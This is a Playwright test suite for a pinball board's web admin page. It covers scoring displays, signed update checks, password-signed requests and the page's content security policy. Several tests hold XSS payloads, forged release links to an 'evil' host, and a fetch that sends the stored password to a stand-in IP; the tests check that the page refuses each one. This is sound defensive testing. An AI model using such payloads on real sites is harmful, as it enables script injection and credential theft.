    # the bold stretch is a piece of the player's own line, not its start or end
    def xs(d):
        return [float(point.split(",")[0]) for point in d[1:].split("L")]

    line = xs(tab.page.locator(".scoregraph .line.p1").get_attribute("d"))
    stretch = xs(bold.get_attribute("d"))
    assert min(line) < min(stretch) and max(stretch) < max(line)
    assert any("Multiball" in status for status in statuses)
    assert "Multiball" not in tab.page.locator(".livegame .eyebrow").text_content()
    assert tab.errors == []


def test_a_streak_is_a_burst_with_more_rises_than_the_games_others(tab):
    # six short bursts of scoring with a rest after each, then scoring that does not stop
    began = []
    score = [0]

    def answer(route):
        if not began:
            began.append(time.time())
        t = time.time() - began[0]
        if t >= 24 or t % 4 < 1.2:
            score[0] += 10
        route.fulfill(
            status=200,
            body=json.dumps(
                {
                    "GameActive": True,
                    "Scores": [score[0], 0, 0, 0],
                    "PlayerUp": 1,
                    "BallInPlay": 1,
                    "PlayersInGame": 1,
                }
            ),
        )

    tab.page.route("**/api/game/status", answer)
    tab.open(settle=23000)
    assert tab.page.locator(".live .arc").count() == 0
    tab.page.wait_for_selector(".live .arc", timeout=10000)
    assert tab.errors == []


def test_leaving_a_page_stops_its_work(tab):
    tab.open()
    for _ in range(40):  # back and forth, faster than any request answers
        for where in PAGES:
            tab.page.evaluate("where => (location.hash = where)", where)
    tab.go("#/about", 2500)
    tab.requests.clear()
    nodes = tab.page.evaluate("() => document.querySelectorAll('*').length")
    tab.page.wait_for_timeout(4000)
    polls = [
        r.url for r in tab.requests if "/api/leaders" in r.url or "/api/scores" in r.url
    ]
    assert polls == [], "the scores page kept asking after it was left"
    # the game itself is watched from every page, by one loop however often the page changed
    assert 1 <= len([r for r in tab.requests if "/api/game/status" in r.url]) <= 9
    assert tab.page.evaluate("() => document.querySelectorAll('*').length") <= nodes + 5
    assert (
        tab.page.evaluate("() => document.querySelectorAll('.fx, dialog').length") == 0
    )
    assert tab.errors == []


def test_update_cut_off_part_way(tab):
    def cut(route):
        route.fulfill(
            status=200, body='{"log": "Writing file 1", "percent": 10}{"log": "Writ'
        )

    tab.page.route("**/api/update/apply", cut)
    tab.open("#/admin/updates", 1500)
    button = tab.page.locator("section[data-id=updates] button").first
    if button.is_enabled():
        button.click()
        tab.page.locator("dialog[open] footer button").last.click()
        tab.page.wait_for_timeout(3000)
    assert tab.errors == []


#
# Nothing that arrives as data runs as code
#
def poison(value):
    if isinstance(value, str):
        return HOSTILE
    if isinstance(value, list):
        return [poison(v) for v in value]
    if isinstance(value, dict):
        # the names of things are data too: an address, a network, a setting
        return {
            (HOSTILE if not k.isidentifier() else k): poison(v)
            for k, v in value.items()
        }
    return value


@pytest.mark.parametrize("system", ["sys11", "em"])
def test_hostile_text_everywhere_is_shown_as_text(chromium, sys11, em, system):
    """Player names, initials, network names, other games' names, faults and
    every other string the board hands over, all replaced with markup that
    runs a script if it is ever put on the page as HTML."""
    session = Session(chromium, sys11 if system == "sys11" else em)

    def hostile(route):
        answer = route.fetch()
        if api(route) in (
            "auth/challenge",
            "update/check",
        ):  # the login must work; release notes are signed HTML
            return route.fulfill(response=answer)
        try:
            body = json.dumps(poison(answer.json()))
        except Exception:
            body = HOSTILE
        route.fulfill(status=answer.status, body=body)

    try:
        session.page.route("**/api/**", hostile)
        session.open(settle=1500)
        for where in PAGES + ["#/admin/network", "#/admin/score_data", "#/scores"]:
            session.go(where, 900)
            for tab_button in session.page.locator(".seg button").all():
                tab_button.click()
                session.page.wait_for_timeout(300)
        (
            session.page.locator(".claimbar").click(timeout=2000)
            if session.page.locator(".claimbar").is_visible()
            else None
        )
        session.page.wait_for_timeout(500)
        assert not session.page.evaluate(
            "() => window.__xss"
        ), "text from the board ran as a script"
        assert (
            session.page.evaluate(
                "() => document.querySelectorAll('img[src=x], svg[onload], main script').length"
            )
            == 0
        )
        assert HOSTILE[:20] in session.page.content().replace("&quot;", '"').replace(
            "&gt;", ">"
        ).replace(
            "&lt;", "<"
        ), "the hostile text never reached the page, so this proved nothing"
        assert [e for e in session.errors if "Content Security Policy" in e] == []
    finally:
        session.close()


RELEASE = {
    "version": "9.9.9",
    "notes": "<b>Signed notes</b>",
    "url": "http://x/u.json",
    "sha256": "0" * 64,
}


def test_release_notes_are_shown_once_their_signature_checks_out(tab):
    tab.page.route(
        "**/api/update/check",
        lambda route: route.fulfill(
            status=200, body=json.dumps(web_dev.signed_release(RELEASE))
        ),
    )
    tab.open("#/admin/updates", 1500)
    assert tab.page.locator(".notes b").text_content() == "Signed notes"
    assert "Update to 9.9.9" in tab.page.locator(".update button").inner_text()
    assert tab.errors == []


def unsigned(answer):
    return {k: v for k, v in answer.items() if k != "signed"}


def other_notes(answer):
    """The signed copy with one word of the notes changed."""
    return dict(
        answer,
        signed=dict(
            answer["signed"],
            payload=answer["signed"]["payload"].replace("Signed", "Forged"),
        ),
    )


def other_fields(answer):
    """The signed copy left alone, the fields beside it changed: the page must use only what was signed."""
    return dict(
        answer, version="10.0.0", notes="<b>Forged notes</b>", url="http://evil/u.json"
    )


def other_signature(answer):
    flipped = base64.b64decode(answer["signed"]["signature"])
    return dict(
        answer,
        signed=dict(
            answer["signed"],
            signature=base64.b64encode(
                flipped[:-1] + bytes([flipped[-1] ^ 1])
            ).decode(),
        ),
    )


def odd_signature(answer):
    return dict(answer, signed=dict(answer["signed"], signature="not base64 !!"))


def huge_signature(answer):
    return dict(
        answer,
        signed=dict(
            answer["signed"], signature=base64.b64encode(b"\xff" * 256).decode()
        ),
    )


@pytest.mark.parametrize(
    "change", [unsigned, other_notes, other_signature, odd_signature, huge_signature]
)
def test_release_notes_that_fail_the_signature_check_are_not_shown(tab, change):
    tab.page.route(
        "**/api/update/check",
        lambda route: route.fulfill(
            status=200, body=json.dumps(change(web_dev.signed_release(RELEASE)))
        ),
    )
    tab.open("#/admin/updates", 1500)
    assert tab.page.locator(".notes").count() == 0
    assert (
        "Forged" not in tab.page.content() and "Signed notes" not in tab.page.content()
    )
    button = tab.page.locator(".update button")
    assert button.inner_text() == "Check again"
    assert "signature check" in tab.page.locator(".update small").inner_text()
    assert tab.errors == []


def update_check(tab, answers):
    """Answer /api/update/check with each of `answers` in turn (the last one from then on) and count the requests."""
    asked = []

    def answer(route):
        asked.append(1)
        status, body = answers[min(len(asked), len(answers)) - 1]
        route.fulfill(status=status, body=json.dumps(body))

    tab.page.route("**/api/update/check", answer)
    return asked


DOWN = (502, {"error": "Could not verify update information: ENOMEM"})
BUSY = (429, {"msg": "cooling down"})


def good():
    return (200, web_dev.signed_release(RELEASE))


def age_kept_release(tab, minutes):
    tab.page.evaluate(
        "(ms) => { const kept = JSON.parse(localStorage.release); kept.at -= ms; localStorage.release = JSON.stringify(kept); }",
        minutes * 60000,
    )


def test_update_check_is_not_asked_again_on_a_reload(tab):
    asked = update_check(tab, [good()])
    tab.open("#/admin/updates", 1500)
    tab.page.reload()
    tab.page.wait_for_timeout(1500)
    assert len(asked) == 1
    assert "Update to 9.9.9" in tab.page.locator(".update button").inner_text()
    assert tab.page.locator(".notes b").text_content() == "Signed notes"


def test_update_check_that_fails_falls_back_on_the_last_good_answer(tab):
    asked = update_check(tab, [good(), DOWN])
    tab.open("#/admin/updates", 1500)
    age_kept_release(tab, 30)
    tab.page.reload()
    tab.page.wait_for_timeout(1500)
    assert len(asked) == 2, "an answer older than ten minutes is asked for again"
    assert "Update to 9.9.9" in tab.page.locator(".update button").inner_text()
    assert tab.errors == []


def test_kept_update_answer_older_than_a_day_is_not_used(tab):
    update_check(tab, [good(), DOWN])
    tab.open("#/admin/updates", 1500)
    age_kept_release(tab, 25 * 60)
    tab.page.reload()
    tab.page.locator(".update button", has_text="Check again").wait_for(timeout=15000)


def test_kept_update_answer_that_was_changed_is_not_used(tab):
    asked = update_check(tab, [good(), DOWN])
    tab.open("#/admin/updates", 1500)
    tab.page.evaluate(
        "() => { localStorage.release = localStorage.release.replace('Signed notes', 'Forged notes'); }"
    )
    tab.page.reload()
    tab.page.locator(".update button", has_text="Check again").wait_for(timeout=15000)
    assert len(asked) == 4, "one good answer, then three tries"
    assert "Forged" not in tab.page.locator("main").inner_html()


@pytest.mark.parametrize(
    "first", [DOWN, BUSY]
)  # BUSY: firmware before the board kept the answer in memory
def test_update_check_tries_again_by_itself(tab, first):
    asked = update_check(tab, [first, good()])
    tab.open("#/admin/updates", 500)
    tab.page.locator(".update button", has_text="Update to 9.9.9").wait_for(
        timeout=15000
    )
    assert len(asked) == 2


def test_check_again_button_after_every_try_failed(tab):
    asked = update_check(tab, [DOWN, DOWN, DOWN, good()])
    tab.open("#/admin/updates", 500)
    button = tab.page.locator(".update button")
    tab.page.locator(".update button", has_text="Check again").wait_for(timeout=15000)
    assert (
        "Could not check for updates" in tab.page.locator(".update small").inner_text()
    )
    button.click()
    tab.page.locator(".update button", has_text="Update to 9.9.9").wait_for(
        timeout=5000
    )
    assert len(asked) == 4 and tab.errors == []


BIN = {"url": "http://x/u.bin", "sha256": "1" * 64}


@pytest.mark.parametrize(
    "board_says, expected",
    [
        (BIN, BIN["url"]),  # a board that reads the smaller file points at it
        ({}, RELEASE["url"]),  # a board that does not keeps to the usual file
        (
            {"url": "http://evil/u.bin", "sha256": "2" * 64},
            RELEASE["url"],
        ),  # not in the signed record
        (
            {"url": BIN["url"], "sha256": "2" * 64},
            RELEASE["url"],
        ),  # signed link, another checksum
    ],
)
def test_update_installs_only_a_file_named_in_the_signed_record(
    tab, board_says, expected
):
    answer = dict(web_dev.signed_release(dict(RELEASE, bin=BIN)), **board_says)
    answer.pop("bin")
    sent = []

    def applied(route):
        sent.append(json.loads(route.request.post_data))
        route.fulfill(status=200, body='{"log": "done", "percent": 100}')

    tab.page.route(
        "**/api/update/check",
        lambda route: route.fulfill(status=200, body=json.dumps(answer)),
    )
    tab.page.route("**/api/update/apply", applied)
    tab.open("#/admin/updates", 1500)
    tab.page.locator(".update button").click()
    tab.page.locator("dialog[open] button", has_text="Update").last.click()
    tab.page.wait_for_timeout(1500)
    assert sent and sent[0]["url"] == expected, sent
    assert sent[0]["sha256"] == (
        BIN["sha256"] if expected == BIN["url"] else RELEASE["sha256"]
    )
    assert sent[0]["skip_signature_check"] is False


def test_only_the_signed_release_information_is_used(tab):
    tab.page.route(
        "**/api/update/check",
        lambda route: route.fulfill(
            status=200, body=json.dumps(other_fields(web_dev.signed_release(RELEASE)))
        ),
    )
    tab.open("#/admin/updates", 1500)
    assert tab.page.locator(".notes b").text_content() == "Signed notes"
    assert "Update to 9.9.9" in tab.page.locator(".update button").inner_text()
    assert "Forged" not in tab.page.content()


def test_the_page_is_built_with_the_key_the_board_checks_updates_with(tmp_path):
    from build import Builder

    shutil.copytree("src/common/web", tmp_path / "build" / "web")
    builder = Builder(str(tmp_path / "build"), "src", "sys11")
    builder.bundle_web.__wrapped__(builder)
    key = re.search(r"\bn=(\d+)", open("src/common/update.py").read()).group(1)
    assert (
        len(key) > 600
        and key in (tmp_path / "build" / "web" / "index.html").read_text()
    )


def test_the_page_works_inside_a_frame_on_another_page(chromium, sys11):
    """People embed a board's page in pages of their own."""
    context = chromium.new_context()
    try:
        page = context.new_page()
        page.set_content(
            f'<iframe src="{sys11.url}/" width="900" height="700"></iframe>'
        )
        frame = page.frame_locator("iframe")
        frame.locator(".board tr").first.wait_for(timeout=8000)
    finally:
        context.close()


def test_policy_stops_a_script_even_if_one_gets_onto_the_page(tab):
    """The second line of defence: release notes are the one place HTML from
    outside is shown as HTML. They are signed, but if a script ever got in
    that way, or any other, the page's policy must refuse to run it."""
    notes = 'Fixes.<img src=x onerror="window.__xss=1"><script>window.__xss=1</script><a href="javascript:window.__xss=1" id=bad>x</a>'
    tab.page.route(
        "**/api/update/check",
        lambda route: route.fulfill(
            status=200,
            body=json.dumps(
                web_dev.signed_release(
                    {
                        "version": "9.9.9",
                        "notes": notes,
                        "url": "http://x/u.json",
                        "sha256": "0" * 64,
                    }
                )
            ),
        ),
    )
    tab.open("#/admin/updates", 1500)
    assert tab.page.locator(".notes").count() == 1
    tab.page.evaluate(
        "() => { const s = document.createElement('script'); s.textContent = 'window.__xss = 1'; document.body.append(s); }"
    )
    tab.page.evaluate(
        "() => document.getElementById('bad') && document.getElementById('bad').click()"
    )
    tab.page.wait_for_timeout(300)
    assert not tab.page.evaluate("() => window.__xss")
    # text handed to a timer is run the way eval runs it, and is refused the same way
    tab.page.evaluate("() => setTimeout('window.__xss = 1', 0)")
    tab.page.wait_for_timeout(200)
    assert not tab.page.evaluate("() => window.__xss")
    # and the page cannot be made to send anything to another machine
    outcome = tab.page.evaluate(
        "() => fetch('http://203.0.113.9/steal?' + localStorage.getItem('password')).then(() => 'sent', () => 'refused')"
    )
    assert outcome == "refused"


def test_policy_is_in_the_page_and_names_only_its_own_script(sys11):
    import base64
    import hashlib
    import re

    page = web_dev.bundle("sys11").decode()
    policy = re.search(
        r'<meta http-equiv="Content-Security-Policy" content="([^"]+)">', page
    )
    assert policy, "the built page has no content security policy"
    scripts = re.findall(r"<script>(.*?)</script>", page, re.S)
    assert len(scripts) == 1
    digest = base64.b64encode(hashlib.sha256(scripts[0].encode()).digest()).decode()
    assert f"script-src 'sha256-{digest}'" in policy.group(1)
    assert "default-src 'none'" in policy.group(1)
    assert "connect-src 'self'" in policy.group(1)
    assert "unsafe-eval" not in policy.group(1)
    assert "script-src 'unsafe-inline'" not in policy.group(1)
    assert page.index("Content-Security-Policy") < page.index("<script>")


#
# The admin password
#
def secrets_in(requests, secret):
    leaks = []
    for request in requests:
        headers = json.dumps(request.headers)
        if (
            secret in request.url
            or secret in headers
            or secret in (request.post_data or "")
        ):
            leaks.append(request.url)
    return leaks


def login(session, password, stay=False):
    dialog = session.page.locator("dialog[open]")
    dialog.locator("input[type=password]").fill(password)
    if stay:
        dialog.locator("input[type=checkbox]").check()
    dialog.locator("footer button").last.click()


def test_password_never_leaves_the_browser(chromium, sys11):
    session = Session(chromium, sys11, logged_in=False)
    try:
        session.open("#/admin/scoring", 1000)
        session.page.locator("section[data-id=scoring] input.switch").first.click()
        login(session, PASSWORD)
        session.page.wait_for_timeout(1200)
        signed = [r for r in session.requests if "x-auth-hmac" in r.headers]
        assert signed, "nothing was sent with the login, so this proved nothing"
        assert secrets_in(session.requests, PASSWORD) == []
        # not asked to stay logged in: nothing is kept once the tab is gone
        # (the kept release answer has links to github.com/warped-pinball in it)
        assert (
            session.page.evaluate(
                "() => JSON.stringify({ ...localStorage, release: '' }) + JSON.stringify(sessionStorage) + document.cookie"
            ).find(PASSWORD)
            == -1
        )
        assert PASSWORD not in session.page.evaluate(
            "() => [...document.querySelectorAll('input')].map((i) => i.value)"
        )
        assert PASSWORD not in session.page.url
        assert session.errors == []
    finally:
        session.close()


def test_wrong_password_is_refused_and_forgotten(chromium, sys11):
    session = Session(chromium, sys11, logged_in=False)
    try:
        before = dict(sys11.board.settings)
        session.open("#/admin/scoring", 1000)
        session.page.locator("section[data-id=scoring] input.switch").first.click()
        login(session, "not-the-password", stay=True)
        session.page.wait_for_timeout(1200)
        assert sys11.board.settings == before, "a setting changed without the password"
        assert session.page.evaluate("() => localStorage.getItem('password')") is None
        assert session.page.locator(".toast").count() >= 1
        # the next try asks again and the right one works
        session.page.locator("section[data-id=scoring] input.switch").first.click()
        login(session, PASSWORD, stay=True)
        session.page.wait_for_timeout(1200)
        assert sys11.board.settings != before
        assert (
            session.page.evaluate("() => localStorage.getItem('password')") == PASSWORD
        )
        # logging out forgets it
        session.page.locator(
            "header.top button[title='Log out'], header.top .logout"
        ).first.click()
        assert session.page.evaluate("() => localStorage.getItem('password')") is None
        assert session.errors == []
    finally:
        sys11.board.settings.update(before)
        session.close()


def test_a_signed_request_cannot_be_replayed(chromium, sys11):
    session = Session(chromium, sys11)
    try:
        session.open("#/admin/scoring", 1000)
        session.page.locator("section[data-id=scoring] input.switch").first.click()
        session.page.wait_for_timeout(1000)
        signed = [
            r
            for r in session.requests
            if "x-auth-hmac" in r.headers and r.method == "POST"
        ]
        assert signed
        first = signed[0]
        again = session.context.request.post(
            first.url,
            headers={
                "x-auth-challenge": first.headers["x-auth-challenge"],
                "x-auth-hmac": first.headers["x-auth-hmac"],
                "content-type": "application/json",
            },
            data=first.post_data,
        )
        assert again.status == 401
        # each request is signed with a fresh challenge
        challenges = [
            r.headers["x-auth-challenge"]
            for r in session.requests
            if "x-auth-challenge" in r.headers
        ]
        assert len(set(challenges)) == len(challenges)
    finally:
        session.close()


def test_cancelling_the_login_changes_nothing(chromium, sys11):
    session = Session(chromium, sys11, logged_in=False)
    try:
        before = dict(sys11.board.settings)
        session.open("#/admin/scoring", 1000)
        switch = session.page.locator("section[data-id=scoring] input.switch").first
        was = switch.is_checked()
        switch.click()
        session.page.locator("dialog[open] footer button").first.click()
        session.page.wait_for_timeout(500)
        assert sys11.board.settings == before
        assert (
            switch.is_checked() == was
        ), "the switch shows a change that was never made"
        assert session.errors == []
    finally:
        session.close()


def test_network_name_is_changed_where_it_is_shown(tab, sys11):
    tab.open()
    tab.go("#/admin/network", 1500)
    page = tab.page
    row = page.locator("dl.kv dd").last
    try:
        assert "WP-AFM" in row.inner_text()
        assert (
            page.get_by_label("Network name", exact=True).count() == 0
        ), "no field until it is asked for"
        page.get_by_role("button", name="Change the network name").click()
        field = page.get_by_label("Network name", exact=True)
        assert field.evaluate("el => el === document.activeElement")
        field.fill("arcade-afm")
        page.keyboard.press("Escape")
        assert (
            sys11.board.settings["network_name"] == ""
            and "ARCADE" not in row.inner_text()
        )
        page.get_by_role("button", name="Change the network name").click()
        page.get_by_label("Network name", exact=True).fill("arcade-afm")
        page.get_by_role("button", name="Save", exact=True).click()
        page.get_by_text("ARCADE-AFM from the next restart").wait_for(timeout=8000)
        assert sys11.board.settings["network_name"] == "ARCADE-AFM"
        assert tab.errors == []
    finally:
        sys11.board.settings["network_name"] = ""


def test_switch_health_names_the_worst_and_tells_which_switch_was_picked(tab):
    tab.open("#/admin/diagnostics", 2500)
    page = tab.page
    worst = page.locator(".worst button")
    assert 1 <= worst.count() <= 5
    assert (
        page.locator(".worst button.red").count() == worst.count()
    ), "the stand-in has more than five red switches"
    assert page.locator(".worst h3").inner_text() == "Least healthy"
    assert worst.nth(0).locator("small").inner_text() == "0%"
    assert page.locator(".tip").is_hidden()
    worst.nth(1).click()
    number = worst.nth(1).locator("b").inner_text()
    assert page.locator(".sw.sel").inner_text() == number
    assert (
        page.locator(".tip").inner_text().startswith(number)
        and "0%" in page.locator(".tip").inner_text()
    )
    page.locator(".sw.green").first.click()
    assert "Working" in page.locator(".tip").inner_text()
    assert (
        page.locator(".worst button.sel").count() == 0
        and page.locator(".sw.sel").count() == 1
    )
    assert tab.errors == []


def test_adjustment_profiles_are_picked_captured_and_renamed_in_one_list(tab, sys11):
    profiles = sys11.board.profiles
    before = [list(p) for p in profiles]
    tab.open("#/admin/adjustments", 2000)
    page = tab.page
    rows = page.locator(".profiles .row")
    try:
        assert rows.count() == 4
        assert "IN USE" in rows.nth(0).inner_text().upper() and "on" in rows.nth(
            0
        ).get_attribute("class")
        assert (
            rows.nth(2).locator("input[type=radio]").is_disabled()
        ), "an empty profile cannot be picked"
        # picking another asks first, and saying no changes nothing
        rows.nth(1).locator("input[type=radio]").click()
        page.locator("dialog[open] footer button").first.click()
        page.wait_for_timeout(600)
        assert profiles[0][1] and not profiles[1][1]
        assert (
            page.locator(".profiles .row")
            .nth(0)
            .locator("input[type=radio]")
            .is_checked()
        )
        sys11.board.game_over = True
        page.locator(".profiles .row").nth(1).locator("input[type=radio]").click()
        page.get_by_role("button", name="Use and restart").click()
        page.wait_for_timeout(1200)
        if profiles[1][
            1
        ]:  # the stand-in may have a game going, which refuses the switch
            assert (
                "IN USE" in page.locator(".profiles .row").nth(1).inner_text().upper()
            )
        # capture into an empty one
        assert (
            page.locator(".profiles .row").nth(2).locator("button.link").inner_text()
            == "Capture"
        )
        page.locator(".profiles .row").nth(2).locator("button.link").click()
        page.locator("dialog[open]").get_by_role(
            "button", name="Capture", exact=True
        ).click()
        page.wait_for_timeout(800)
        assert profiles[2][2]
        # an empty profile can be named before anything is captured into it
        assert not profiles[3][2]
        page.get_by_role("button", name="Rename Profile 4").click()
        field = page.get_by_label("Name of profile 4")
        field.fill("Party")
        field.press("Enter")
        page.wait_for_timeout(800)
        assert profiles[3][0] == "Party" and not profiles[3][2]
        assert (
            page.locator(".profiles .row")
            .nth(3)
            .locator("input[type=radio]")
            .is_disabled()
        )
        # rename where the name is shown
        page.get_by_role("button", name="Rename Tournament").click()
        field = page.get_by_label("Name of profile 2")
        field.fill("<b>League</b>")
        field.press("Enter")
        page.wait_for_timeout(800)
        assert profiles[1][0] == "<b>League</b>"
        assert "<b>League</b>" in page.locator(".profiles .row").nth(1).inner_text()
        assert tab.errors == []
    finally:
        profiles[:] = before


def test_header_comes_back_on_a_small_scroll_up(tab):
    tab.open("#/admin", 2000)
    page = tab.page
    top = lambda: round(page.locator("header.top").bounding_box()["y"])  # noqa: E731
    assert top() == 0
    page.mouse.move(400, 300)
    page.mouse.wheel(0, 900)
    page.wait_for_timeout(600)
    assert (
        page.evaluate("scrollY") > 500 and top() < -40
    ), "out of the way while reading down"
    page.mouse.wheel(0, -40)
    page.wait_for_timeout(600)
    assert page.evaluate("scrollY") > 500 and top() == 0
    assert tab.errors == []


def test_help_ends_with_a_plain_list_of_ways_to_reach_us(tab):
    tab.open("#/admin/help", 2000)
    fold = tab.page.locator("details", has_text="Something else")
    fold.locator("summary").click()
    assert fold.locator(".links a").all_text_contents() == [
        "GitHub",
        "Discord",
        "Email",
        "Facebook",
        "Pinside",
        "YouTube",
    ]
    assert tab.errors == []


def test_about_shows_a_video_only_when_youtube_answers(tab):
    tab.open("#/about", 2000)
    assert (
        tab.page.locator(".video").is_hidden()
        and tab.page.locator("iframe").count() == 0
    ), "no way out to YouTube here"
    dot = base64.b64decode(
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg=="
    )
    tab.page.route(
        "https://i.ytimg.com/**",
        lambda route: route.fulfill(body=dot, content_type="image/png"),
    )
    tab.page.route(
        "https://www.youtube-nocookie.com/**",
        lambda route: route.fulfill(body="<p>video</p>", content_type="text/html"),
    )
    tab.go("#/scores", 800)
    tab.go("#/about", 1500)
    frame = tab.page.locator(".video iframe")
    assert frame.is_visible() and frame.get_attribute("src").startswith(
        "https://www.youtube-nocookie.com/embed/videoseries?list=UU"
    )
    assert (
        tab.page.frame_locator(".video iframe").locator("p").inner_text() == "video"
    ), "the page's policy refused the player"
    assert tab.errors == []
